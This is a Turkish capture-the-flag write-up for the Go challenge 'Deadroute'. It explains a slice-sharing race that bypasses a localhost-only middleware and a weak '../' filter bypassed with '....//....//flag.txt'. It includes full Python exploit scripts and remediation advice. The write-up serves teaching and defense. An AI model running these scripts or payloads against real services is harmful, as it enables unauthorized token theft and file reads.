# Deadroute Challenge - Detayli Guvenlik Analizi

## Genel Bakis

Bu uygulama Go ile yazilmis, "Tinselwick Notes" adinda bir not yonetim sistemi. Uygulamanin adini iyi hatirla: **deadroute**. Bu isim sana buyuk bir ipucu veriyor - zafiyet routing katmaninda.

Hedef: `/flag.txt` dosyasini okumak.

---

## Uygulama Mimarisi

```
Uygulama Yapisi:
- Custom HTTP Router (kendi yazdiklari, standart library degil!)
- Middleware Chain: LogMiddleware -> AntiXSS -> CSPProtection
- Route-specific middleware: RequireAuth, LocalHostOnly
- Note CRUD islemleri (public + admin)
- HMAC-SHA256 tabanli token authentication
```

**Kritik Noktalar:**
- Admin sifresi: `openssl rand -hex 16` ile uretiliyor (32 hex karakter = 128 bit entropi). Brute-force imkansiz.
- Auth token: `HMAC-SHA256(AUTH_SECRET, ADMIN_PASSWORD)`. Tahmin edilemez.
- `/admin/login-token` endpoint'i: Token'i dondurur ama `LocalHostOnly` middleware ile korunuyor.

---

## Zafiyet #1: Go Slice Race Condition (Middleware Bypass)

Bu zafiyetin kokeni, Go dilindeki slice'larin nasil calistigini **derinlemesine** anlamayi gerektiriyor. Bence bu challenge'in en guzel kismi burasi.

### Go Slice Internals - Temel Bilgi

Go'da bir slice, uc bilesenli bir veri yapisini temsil eden bir "header"dir:

```
slice header = {
    pointer: backing array'e isaret eder,
    length:  kullanilan eleman sayisi,
    capacity: backing array'in toplam kapasitesi
}
```

**Kritik kural:** `mws := r.mws` yaptiginda, yeni bir slice header kopyalanir ama **backing array PAYLASIMLI kalir**. Bu, iki farkli slice degiskeninin ayni bellegi gosterebilecegi anlamina gelir.

### Zafiyetli Kod: `router.go`

Middleware zinciri her request geldiginde runtime'da kuruluyor. `Get` metoduna bakalim:

```go
func (r *Router) Get(pattern string, h ...Handler) {
    r.mu.Lock()
    routeKey := "GET:" + pattern
    r.routes[routeKey] = func(w http.ResponseWriter, req *http.Request) {
        // ...
        r.mu.RLock()
        mws := r.mws           // <-- BURADA: slice header kopyalaniyor
        r.mu.RUnlock()          //     ama backing array PAYLASIMLI!

        for _, handler := range h {
            mws = append(mws, getMWFromHandler(handler))  // <-- BURADA: shared array'e yaziliyor!
        }

        // Middleware chain'i olustur
        handler := http.Handler(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {}))
        for i := len(mws) - 1; i >= 0; i-- {
            handler = mws[i](handler)
        }
        handler.ServeHTTP(w, req)
    }
    r.mu.Unlock()
}
```

### Neden Sorunlu?

Uygulama baslarken 3 global middleware ekleniyor:

```go
r.UseMiddleware(models.LogMiddleware)   // index 0
r.UseMiddleware(models.AntiXSS)         // index 1
r.UseMiddleware(models.CSPProtection)   // index 2
```

Go'nun `append` davranisi:
- `nil` -> append -> cap=1
- len=1, cap=1 -> append -> cap=2
- len=2, cap=2 -> append -> cap=4
- len=3, cap=4 -> **append yapar, yeni allocation YAPMAZ** (cap yeterli!)

Yani 3 middleware'den sonra: `r.mws` = `{ptr: 0xABC, len: 3, cap: 4}`

Bir request geldiginde `mws := r.mws` yapildiginda:
- `mws` = `{ptr: 0xABC, len: 3, cap: 4}` (AYNI backing array!)

Sonra `append(mws, newHandler)` yapildiginda:
- cap (4) > len (3) oldugu icin **yeni allocation yapilmaz**
- Dogrudan `0xABC[3]`'e yazilir (backing array'in 4. elemani)
- **SORUN:** Tum concurrent request'ler ayni `0xABC[3]` adresine yaziyor!

### Saldiri Senaryosu

**Hedef route:**
```go
r.Get("/admin/login-token", models.LocalHostOnly, http.HandlerFunc(adminController.LoginToken))
```

Bu route'un handler'i calistiginda:
```
Adim 1: mws = [Log, AntiXSS, CSP]           // len=3, cap=4, shared array
Adim 2: append(mws, LocalHostOnly)            // shared_array[3] = LocalHostOnly, len=4, cap=4
Adim 3: append(mws, LoginTokenMW)             // cap asiliyor! YENI array tahsis edilir
                                               // indices 0-3 ESKi array'den KOPYALANIR
```

**Concurrent public route** (ornegin `GET /`):
```go
r.Get("/", http.HandlerFunc(noteController.PublicNotesPage))
```

Bu route'un handler'i:
```
Adim 1: mws = [Log, AntiXSS, CSP]           // len=3, cap=4, AYNI shared array!
Adim 2: append(mws, PublicNotesPageMW)        // shared_array[3] = PublicNotesPageMW
```

### Race Condition Penceresi

```
       /admin/login-token handler              GET / handler
       ===========================              =============

T1:    mws = r.mws (shared array)
T2:    append -> array[3] = LocalHostOnly
                                                mws = r.mws (shared array)
T3:    <<<< RACE WINDOW >>>>                    append -> array[3] = PublicNotesPage
T4:    append -> YENi array tahsis et,
       array[0..3]'u KOPYALA
       !! array[3] artik PublicNotesPage !!
```

**T3 aninda** concurrent `GET /` request'i `shared_array[3]`'e `PublicNotesPage` yaziyor.
**T4 aninda** `/admin/login-token` handler'i yeni array tahsis ederken index 3'u kopyaliyor — ama artik orada `LocalHostOnly` degil, `PublicNotesPage` var!

**Sonuc:** Middleware zinciri soyle olur:
```
Beklenen:  Log -> AntiXSS -> CSP -> LocalHostOnly -> LoginToken
Gerceklesen: Log -> AntiXSS -> CSP -> PublicNotesPage -> LoginToken
```

`LocalHostOnly` kontrolu **tamamen bypass edildi**! `LoginToken` fonksiyonunun icinde ayrica bir localhost kontrolu yok:

```go
func (c *AdminController) LoginToken(w http.ResponseWriter, r *http.Request) {
    token := models.GenerateAuthToken()
    w.Header().Set("Content-Type", "text/plain")
    w.Write([]byte(token))  // Token dogrudan yaziliyor, ekstra kontrol yok!
}
```

### Race Condition Exploit

```python
import requests
import concurrent.futures
import re

TARGET = "http://localhost:4445"

def request_public():
    """Public endpoint'e istek at - shared array'i kirletmek icin"""
    try:
        requests.get(f"{TARGET}/", timeout=2)
    except:
        pass

def request_token():
    """Login token endpoint'ine istek at"""
    try:
        r = requests.get(f"{TARGET}/admin/login-token", timeout=2)
        return r.status_code, r.text
    except:
        return None, None

token = None

# Cok sayida concurrent istek gonder
for attempt in range(100):
    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
        # Karistir: public + token istekleri ayni anda
        futures_public = [executor.submit(request_public) for _ in range(10)]
        futures_token = [executor.submit(request_token) for _ in range(10)]

        for f in concurrent.futures.as_completed(futures_token):
            status, text = f.result()
            if status == 200 and text and len(text) == 64:
                # 64 hex karakter = gecerli HMAC-SHA256 token
                # (PublicNotesPage HTML'i cok daha uzun olur)
                token = text.strip()
                break
            elif status == 200 and text and len(text) > 64:
                # Race hit ama PublicNotesPage HTML + token birlikte geldi
                # Token response'un sonunda olacak
                potential_token = text[-64:]
                if re.match(r'^[0-9a-f]{64}$', potential_token):
                    token = potential_token
                    break

    if token:
        print(f"[+] Token bulundu: {token}")
        break

if not token:
    print("[-] Race condition yakalanamadi, tekrar dene")
```

> **Not:** Race condition'in tutmasi icin birden fazla deneme gerekebilir. Asil mesele, `GET /` ve `GET /admin/login-token` isteklerini **ayni anda** gondermektir.

---

## Zafiyet #2: Path Traversal (Directory Traversal via Weak Sanitization)

Token'i elde ettikten sonra, `/flag.txt` dosyasini okumamiz gerekiyor. Bunun icin `ReadNote` fonksiyonundaki zayif sanitizasyonu kullanacagiz.

### Zafiyetli Kod: `note_controller.go:99-102`

```go
func (c *NoteController) ReadNote(w http.ResponseWriter, r *http.Request) {
    // ... auth check ...

    noteID := r.URL.Query().Get("id")
    // ...

    // "Sanitization" - ZAYIF!
    noteID = strings.ReplaceAll(noteID, "../", "")

    filePath := filepath.Join(c.notesDir, noteID)
    content, err := ioutil.ReadFile(filePath)
    // ...
}
```

### Neden Zayif?

`strings.ReplaceAll` fonksiyonu **tek bir geciste** tum `../` pattern'lerini siler. Ama bu **recursive degildir** - yani silme isleminden sonra ortaya cikan yeni `../` pattern'lerini yakalamaz.

### Bypass Teknigi

Payload: `....//`

```
Orjinal string:   . . . . / /
Pozisyonlar:      0 1 2 3 4 5

"../" pattern araniyor:
- Pozisyon 2-4: '.', '.', '/' --> ESLESTI! Siliniyor.

Silindikten sonra kalan:
  Pozisyon 0-1: '.', '.'
  Pozisyon 5:   '/'

Sonuc: "../"
```

Adim adim:
1. `....//` icindeki `../` (pozisyon 2-4) silinir
2. Geriye `../` kalir (pozisyon 0-1'deki `..` + pozisyon 5'teki `/`)

Bu pattern'i zincirlersek: `....//....//flag.txt`

```
strings.ReplaceAll("....//....//flag.txt", "../", "")

Ilk esleme:  pozisyon 2-4'teki "../" silinir
Ikinci esleme: pozisyon 8-10'daki "../" silinir (orjinal string'deki pozisyonlar)

Sonuc: "../../flag.txt"
```

### Dosya Yolu Hesaplamasi

```
Uygulama calisma dizini: /app
Notes dizini:            /app/notes
Flag dosyasi:            /flag.txt

filepath.Join("notes", "../../flag.txt")
  = "notes/../../flag.txt"     (birlestirme)
  = "../flag.txt"              (normalizasyon: notes/.. = ., ./.. = ..)

/app/../flag.txt = /flag.txt   (hedef dosya!)
```

### Public vs Admin Endpoint Karsilastirmasi

Ilginc bir nokta: **public** endpoint daha guvenli, **admin** endpoint daha zayif!

```go
// PUBLIC (guvenli) - note_controller.go:271
if strings.Contains(noteID, "..") {    // ".." ICERIYOR MU? Evet -> engelle
    http.Error(w, "Invalid note ID", http.StatusBadRequest)
    return
}

// ADMIN (zayif) - note_controller.go:100
noteID = strings.ReplaceAll(noteID, "../", "")  // "../" SIL (tek gecis, bypass edilebilir)
```

Public endpoint `..` substring'ini kontrol ediyor ki bu bypass edilemez (cunku `..` her turlu lazim). Ama admin endpoint sadece `../` pattern'ini siliyor, ki bunu yukarida gosterdik.

---

## Tam Exploit Zinciri (Full Attack Chain)

```
Adim 1: Race Condition -> LocalHostOnly bypass -> Auth token elde et
Adim 2: Token ile cookie set et -> Admin erisimi
Adim 3: Path traversal ile /flag.txt oku
```

### Adim 1: Auth Token Elde Etme

Cok sayida **esanli (concurrent)** HTTP istegi gonder:
- `GET /` (veya baska bir public route) -> shared array'i kirletmek icin
- `GET /admin/login-token` -> LocalHostOnly bypass'landiginda token alinir

### Adim 2: Cookie Ayarlama

```
Cookie: santa_auth=<elde_edilen_64_hex_karakter_token>
```

### Adim 3: Flag Okuma

```
GET /admin/notes/read?id=....//....//flag.txt
Cookie: santa_auth=<token>
```

**Response:**
```json
{
    "id": "....//....//flag.txt",
    "title": "fake{flag}",
    "content": "",
    "date": "2026-03-23 12:00:00"
}
```

Flag, `title` alaninda doner. Cunku `/flag.txt` dosyasinin icerigi (`fake{flag}`) tek satirlik ve `TITLE: ` prefiksi yok, bu yuzden `strings.TrimPrefix` bir sey yapmaz ve icerik dogrudan title olarak doner.

---

## Tam Exploit Script'i

```python
#!/usr/bin/env python3
"""
Deadroute CTF Challenge - Full Exploit
Vulnerability Chain: Go Slice Race Condition + Path Traversal
"""

import requests
import concurrent.futures
import re
import sys

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:4445"
TOKEN_LEN = 64  # HMAC-SHA256 hex output = 64 karakter
HEX_PATTERN = re.compile(r'^[0-9a-f]{64}$')

def flood_public():
    """Public route'a istek gonder - backing array'i boz"""
    try:
        requests.get(f"{TARGET}/", timeout=3)
    except:
        pass

def try_get_token():
    """Login-token endpoint'ine istek gonder"""
    try:
        r = requests.get(f"{TARGET}/admin/login-token", timeout=3)
        return r.status_code, r.text
    except:
        return None, None

def extract_token(status, text):
    """Response'dan token cikar"""
    if not text or status != 200:
        return None

    text = text.strip()

    # Temiz response (sadece token)
    if HEX_PATTERN.match(text):
        return text

    # Race hit: HTML + token birlesik geldi, token sonda
    if len(text) > TOKEN_LEN:
        tail = text[-TOKEN_LEN:]
        if HEX_PATTERN.match(tail):
            return tail

    return None

# ========== ADIM 1: Race Condition ile Token Elde Et ==========
print("[*] Adim 1: Race condition ile auth token elde ediliyor...")

token = None
MAX_ATTEMPTS = 200

for attempt in range(1, MAX_ATTEMPTS + 1):
    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as pool:
        # Public ve token isteklerini KARISTIR
        futures_p = [pool.submit(flood_public) for _ in range(15)]
        futures_t = [pool.submit(try_get_token) for _ in range(15)]

        for f in concurrent.futures.as_completed(futures_t):
            status, text = f.result()
            t = extract_token(status, text)
            if t:
                token = t
                break

    if token:
        print(f"[+] Deneme #{attempt} - Token bulundu: {token}")
        break

    if attempt % 20 == 0:
        print(f"[*] {attempt} deneme yapildi, devam ediyor...")

if not token:
    print("[-] Token elde edilemedi. Sunucuyu kontrol edip tekrar dene.")
    sys.exit(1)

# ========== ADIM 2: Token ile Authenticate Ol ==========
print("[*] Adim 2: Token ile oturum aciliyor...")

session = requests.Session()
session.cookies.set("santa_auth", token)

# Dogrulama
r = session.get(f"{TARGET}/admin")
if r.status_code == 200 and "Tinselwick" in r.text:
    print("[+] Admin paneline erisim saglandi!")
else:
    print(f"[-] Auth basarisiz (status={r.status_code}). Token gecersiz olabilir.")
    sys.exit(1)

# ========== ADIM 3: Path Traversal ile Flag Oku ==========
print("[*] Adim 3: Path traversal ile /flag.txt okunuyor...")

# ....// -> ../ (after sanitization)
# ....//....//flag.txt -> ../../flag.txt -> /flag.txt
payload = "....//....//flag.txt"

r = session.get(f"{TARGET}/admin/notes/read", params={"id": payload})

if r.status_code == 200:
    data = r.json()
    flag = data.get("title", "") or data.get("content", "")
    print(f"\n{'='*50}")
    print(f"[+] FLAG: {flag}")
    print(f"{'='*50}")
else:
    print(f"[-] Path traversal basarisiz (status={r.status_code})")
    print(f"    Response: {r.text}")
```

---

## Ogrenilebilecek Dersler

### 1. Asla Kendi Router/Framework'unu Yazma (Zorunlu Degilse)

Go standart kutuphanesi (`net/http.ServeMux`) veya populer router'lar (gorilla/mux, chi, gin) yillardir test edilmis ve guvenli. Custom router'lar, Go'nun ince ayrintilarina (slice semantics, goroutine safety) hakim olmayan gelistiriciler tarafindan yazildiginda bu tur bug'lara acik hale gelir.

### 2. Go'da Slice Kopyalama Tuzagi

```go
// YANLIS - backing array paylasimi
mws := r.mws
mws = append(mws, newItem)  // shared array'i kirletiyor!

// DOGRU - gercek kopya
mws := make([]Middleware, len(r.mws))
copy(mws, r.mws)
mws = append(mws, newItem)  // kendi array'ine yazar
```

Bu Go'nun en bilinen tuzaklarindan biridir. `append` fonksiyonu **bazen** yeni array tahsis eder (kapasite yetersizse), **bazen** etmez (kapasite yeterliyse). Bu davranis belirsizligi, concurrent ortamlarda data race'lere yol acar.

### 3. Blacklist Degil, Whitelist Sanitization Kullan

```go
// ZAYIF (blacklist) - bypass edilebilir
noteID = strings.ReplaceAll(noteID, "../", "")

// DAHA IYI (whitelist) - sadece izin verilen karakterler
if !regexp.MustCompile(`^[a-zA-Z0-9_-]+$`).MatchString(noteID) {
    http.Error(w, "Invalid note ID", http.StatusBadRequest)
    return
}

// EN IYISI - filepath.Clean + prefix kontrolu
cleanPath := filepath.Clean(filepath.Join(notesDir, noteID))
if !strings.HasPrefix(cleanPath, filepath.Clean(notesDir) + string(os.PathSeparator)) {
    http.Error(w, "Invalid note ID", http.StatusBadRequest)
    return
}
```

### 4. Defense in Depth (Derinlemesine Savunma)

Bu uygulamada ilginc bir durum var: `ReadNote` fonksiyonu hem middleware (`RequireAuth`) hem de fonksiyon icinde (`CheckAuth`) auth kontrolu yapiyor. Bu iyi bir pratik! Ama `LoginToken` fonksiyonu icinde localhost kontrolu **yapmiyor** - sadece middleware'e guvenyor. Eger `LoginToken` icinde de kontrol olsaydi, race condition bile ise yaramayacakti.

```go
// LoginToken - savunmasiz
func (c *AdminController) LoginToken(w http.ResponseWriter, r *http.Request) {
    // LocalHostOnly middleware'ine guveniyoruz... ama ya bypass edilirse?
    token := models.GenerateAuthToken()
    w.Write([]byte(token))
}

// Daha guvenli versiyon
func (c *AdminController) LoginToken(w http.ResponseWriter, r *http.Request) {
    host, _, _ := net.SplitHostPort(r.RemoteAddr)
    if host != "127.0.0.1" && host != "::1" {
        http.Error(w, "Forbidden", http.StatusForbidden)
        return
    }
    token := models.GenerateAuthToken()
    w.Write([]byte(token))
}
```

---

## Ozet Tablo

| Zafiyet | Dosya | Satir | Tur | Etki |
|---------|-------|-------|-----|------|
| Slice Race Condition | `models/router.go` | 86-89 (Get metodu) | Race Condition / CWE-362 | Middleware bypass (LocalHostOnly, RequireAuth) |
| Zayif Path Sanitization | `controllers/note_controller.go` | 100 | Path Traversal / CWE-22 | Arbitrary file read |
| Eksik Defense-in-Depth | `controllers/admin_controller.go` | 26-30 | Insecure Design / CWE-657 | LoginToken'da ic kontrol yok |

---

*Bu analiz egitim amaclidir. Ogrendigin teknikleri sadece izinli test ortamlarinda ve CTF yarismalarinda kullan.*
